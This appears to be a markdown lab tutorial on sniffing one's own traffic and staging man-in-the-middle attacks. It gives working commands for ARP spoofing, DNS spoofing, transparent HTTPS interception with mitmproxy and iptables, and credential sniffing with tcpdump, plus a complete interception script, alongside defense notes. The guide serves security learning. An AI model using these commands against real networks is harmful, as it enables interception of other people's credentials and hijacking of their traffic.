# Network Sniffing & MITM Lab

## Overview

Set up a local lab to capture and analyze your own network traffic, then perform man-in-the-middle attacks on yourself to understand how data leaks and how attackers intercept traffic.

**WARNING: Only use these techniques on your own network and devices. Unauthorized sniffing is illegal.**

---

## 1. Sniffing Your Own Traffic

### Install tools

```bash
sudo apt install -y tcpdump tshark wireshark nmap netcat-openbsd dsniff bettercap
```

### Capture all traffic on your interface

```bash
# Live view
sudo tcpdump -i any -n -v

# Save to file for analysis
sudo tcpdump -i any -w capture.pcap

# Read saved file
tcpdump -r capture.pcap -n
```

### Filter for specific protocols

```bash
# HTTP (unencrypted web)
sudo tcpdump -i any port 80 -A

# DNS queries
sudo tcpdump -i any port 53 -n

# Telnet (plaintext passwords)
sudo tcpdump -i any port 23 -X

# FTP (plaintext credentials)
sudo tcpdump -i any port 21 -A
```

### Wireshark (GUI)

```bash
sudo wireshark
```

In Wireshark:
- Select your interface
- Apply filters like `http.request`, `dns`, `tcp.port==80`
- Follow TCP streams to see full conversations
- Export objects (files transferred over HTTP)

---

## 2. ARP Spoofing — MITM on Your Own LAN

### How it works

Send fake ARP replies to poison the target's ARP cache, making them send traffic through your machine instead of the router.

### Using arpspoof (dsniff)

```bash
# Enable IP forwarding
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Tell target you are the router
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1

# Tell router you are the target
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.10
```

Now traffic between target and router flows through your machine. Capture it:

```bash
sudo tcpdump -i eth0 host 192.168.1.10
```

### Using bettercap (all-in-one)

```bash
sudo bettercap -eval "set net.sniff.verbose true; net.probe on; net.sniff on"

# ARP spoof a specific target
sudo bettercap -eval "set arp.spoof.targets 192.168.1.10; arp.spoof on; net.sniff on"
```

### Detect ARP spoofing on your network

```bash
# Check for duplicate IPs with different MACs
arp -a

# Use nmap to verify
sudo nmap -sP 192.168.1.0/24

# Static ARP entry (prevents spoofing)
sudo arp -s 192.168.1.1 AA:BB:CC:DD:EE:FF
```

---

## 3. Sniffing Your Own HTTPS (with your own cert)

### Generate a self-signed CA

```bash
# Create CA
openssl genrsa -out ca.key 2048
openssl req -new -x509 -days 365 -key ca.key -out ca.crt

# Generate server cert signed by your CA
openssl genrsa -out server.key 2048
openssl req -new -key server.key -out server.csr
openssl x509 -req -days 365 -in server.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out server.crt
```

### Set up mitmproxy

```bash
sudo apt install -y mitmproxy

# Run transparent proxy
mitmproxy --mode transparent --listen-port 8080

# Redirect HTTP traffic to mitmproxy
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 80 -j REDIRECT --to-port 8080
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 443 -j REDIRECT --to-port 8080
```

Install the mitmproxy CA cert on the target device.

---

## 4. Practice Lab — Sniff Your Own Browser

### What you'll see

Run this while browsing a non-HTTPS site:

```bash
sudo tcpdump -i any port 80 -A | grep -E "(GET|POST|Cookie|password|login)"
```

You'll likely see:
- Session cookies in plaintext
- Form data including usernames/passwords (if site is HTTP)
- Referrer URLs revealing pages you visited

### Test with a local HTTP server

```bash
# Set up a fake login page
sudo apt install -y apache2
echo '<form method="POST" action="/login"><input name="user"><input name="pass" type="password"><input type="submit"></form>' | sudo tee /var/www/html/index.html

# On another machine, visit http://YOUR_IP

# Sniff credentials
sudo tcpdump -i any port 80 -A | grep "pass="
```

---

## 5. DNS Spoofing (Local Lab)

### Using dnsspoof

```bash
# Create a hosts file for spoofed domains
echo "192.168.1.5 *.google.com" > /tmp/dnsspoof.hosts

# Start DNS spoofing
sudo dnsspoof -i eth0 -f /tmp/dnsspoof.hosts
```

All DNS queries for google.com now resolve to 192.168.1.5 (your machine). Run a fake server there:

```bash
# Serve a fake page
sudo python3 -m http.server 80
```

### Using bettercap

```bash
sudo bettercap -eval "set dns.spoof.all true; dns.spoof on"
```

---

## 6. Full MITM Test Scenario

```bash
#!/bin/bash
# Lab: Intercept your own HTTP traffic

# 1. Enable IP forwarding
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# 2. Start ARP spoof (replace IPs with your router and target)
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1 &
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.10 &

# 3. Start capture
sudo tcpdump -i eth0 host 192.168.1.10 -w mitm-capture.pcap &

# 4. Launch mitmproxy for HTTPS inspection
mitmproxy --mode transparent --listen-port 8080 &

# 5. Redirect traffic to mitmproxy
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 80 -j REDIRECT --to-port 8080
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 443 -j REDIRECT --to-port 8080

echo "MITM lab active. Target should visit http://mitm.it to install CA cert."
echo "Press Enter to stop..."
read

# Cleanup
sudo killall arpspoof tcpdump mitmproxy
sudo iptables -t nat -F
```

---

## 7. Tools Summary

| Tool | Purpose |
|---|---|
| `tcpdump` | Command-line packet capture |
| `tshark` / `wireshark` | GUI/CLI protocol analyzer |
| `arpspoof` | ARP cache poisoning |
| `bettercap` | All-in-one MITM framework |
| `mitmproxy` | HTTPS interception proxy |
| `dnsspoof` | DNS response forgery |
| `nmap` | Network discovery |
| `sslstrip` | Strip HTTPS to HTTP (downgrade attack) |

---

## Defense Notes

- **HTTPS prevents sniffing** of content (but not metadata)
- **ARP spoofing detection:** use `arpwatch` or `snort`
- **Static ARP entries** prevent ARP poisoning
- **Use VPN/Tor** on untrusted networks
- **Always verify certificates** before trusting
- **Set your browser to HTTPS-only mode**
- Test this lab, then apply the defenses to secure your real traffic
